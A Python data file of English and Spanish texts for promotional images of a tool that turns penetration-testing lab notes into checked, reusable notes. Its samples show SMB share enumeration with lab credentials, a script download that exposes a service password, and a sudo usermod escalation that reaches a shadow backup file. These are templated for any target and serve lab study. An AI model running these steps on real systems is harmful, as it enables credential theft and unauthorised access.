"""Texts of the pictures. The notes are real: they are what Misfire wrote in a test, from the made-up course."""

HOW = {
    "en": [("Write", "`/misfire:write` reads the section, your writeup, the walkthrough and the cheatsheet, and writes notes for any target."),
           ("Check", "A program looks for options that do not exist, lab names, undefined placeholders and clean-ups that do damage."),
           ("Review", "Another agent reads the notes next to the material. It can read and report, never edit."),
           ("Decide", "What cannot be confirmed stays marked as unverified. Keeping a finding needs your reason in writing."),
           ("Close", "Only the program can close a module. From then on, no edit gets in without your permission.")],
    "es": [("Redactar", "`/misfire:write` lee la sección, tu writeup, el walkthrough y la cheatsheet, y escribe apuntes para cualquier objetivo."),
           ("Comprobar", "Un programa busca opciones que no existen, nombres del laboratorio, placeholders sin definir y limpiezas que hacen daño."),
           ("Revisar", "Otro agente lee los apuntes junto al material. Puede leer e informar, nunca editar."),
           ("Decidir", "Lo que no se puede confirmar se queda marcado como sin verificar. Aceptar un aviso exige tu motivo por escrito."),
           ("Cerrar", "Solo el programa puede cerrar un módulo. Desde entonces, nada entra sin tu permiso.")],
}

NOTES = {
    "en": {
        "titles": ("What you have: a lab diary", "What you get: notes for any target"),
        "before": [("s", "Step 1 — List the shares"), ("p", "I start with the account I was given and look at what it can read on [[CIDER01]]."),
                   ("c", "nxc smb [[192.168.56.20]] -u [[basil.thyme]] -p '[[Marmalade!23]]' --shares"), ("c", "SMB   [[192.168.56.20]]  445  [[CIDER01]]  [[HarvestPlans]]  READ"),
                   ("s", "Step 2 — Read the script"), ("c", "smbclient //[[192.168.56.20]]/[[HarvestPlans]] -U '[[orchard.lab]]\\[[basil.thyme]]%[[Marmalade!23]]' -c 'get [[press_backup.ps1]]'"),
                   ("c", "getting file \\[[press_backup.ps1]] of size 412 as [[press_backup.ps1]] (201.1 KiloBytes/sec)"),
                   ("p", "The script maps a drive with the account `[[svc_press]]` and its password in clear text."), ("q", "Answer: `[[svc_press]]`")],
        "after": [("h", "1. Shares: passwords left in files"),
                  ("p", "**Attack chain:** any domain account → files it can read in the shares → password of another account → whatever that account can do."),
                  ("p", "**OpSec:** trying one password against many accounts can lock them out. Do step 5 before you reuse one."),
                  ("s", "Step 1 — List the shares"), ("c", "nxc smb <RHOST> -u <USER> -p '<PASS>' --shares"),
                  ("p", "**Expected result:** the shares of the machine, with the permissions of the account in each one. The ones with `READ` are worth a look."),
                  ("s", "Step 3 — Read one file"), ("c", "smbclient //<RHOST>/<SHARE> -U '<DOMAIN>\\<USER>%<PASS>' -c 'get <FILE>'"),
                  ("s", "Annex A — Same list of shares with CrackMapExec"), ("c", "crackmapexec smb <RHOST> -u <USER> -p '<PASS>' --shares"),
                  ("q", "**Unverified:** not run, and not checked against the tool.")],
    },
    "es": {
        "titles": ("Lo que tienes: un diario del laboratorio", "Lo que obtienes: apuntes para cualquier objetivo"),
        "before": [("s", "Step 1 — Join the group"), ("p", "The user `[[juniper]]` may run `usermod` with sudo on `[[still01]]`."), ("c", "sudo -l\nsudo usermod -aG backup [[juniper]]"),
                   ("c", "(root) NOPASSWD: /usr/sbin/usermod -aG * [[juniper]]"), ("s", "Step 2 — New session, and read the copy"),
                   ("c", "ssh [[juniper]]@[[192.168.56.30]]\nfind / -group backup -readable -type f 2>/dev/null"), ("c", "/var/backups/[[shadow.bak]]"),
                   ("s", "Step 4 — Clean-up"), ("c", "sudo gpasswd -d [[juniper]] backup"), ("c", "Removing user [[juniper]] from group backup")],
        "after": [("h", "2. Entrar en un grupo con un permiso de sudo sobre usermod"),
                  ("p", "**Cadena de ataque:** regla de sudo sobre `usermod` → pertenencia a un grupo con más permisos → lo que ese grupo permita."),
                  ("c", "sudo -l\nsudo usermod -aG <GROUP> <USER>"),
                  ("p", "**La pertenencia nueva solo vale en una sesión nueva.** La que tienes abierta conserva los grupos con los que empezó, así que entra otra vez y compruébalo:"),
                  ("c", "ssh <USER>@<RHOST>\nid"),
                  ("p", "**Limpieza:** saca la cuenta del grupo solo si la añadiste tú; lo sabes por el estado inicial que apuntaste."), ("c", "sudo gpasswd -d <USER> <GROUP>"),
                  ("q", "**Antes de añadir la cuenta, comprueba que podrás quitarla.** Una regla que solo autoriza `usermod -aG` sirve para añadir, no para quitar.")],
    },
}

SOCIAL = "Cybersecurity notes that get checked before you trust them"
MARKS = "hhhhhhhbhhhhhhhhuhhhhhhhhhhbhhhhhhhhhhhhhuhhhhhh"
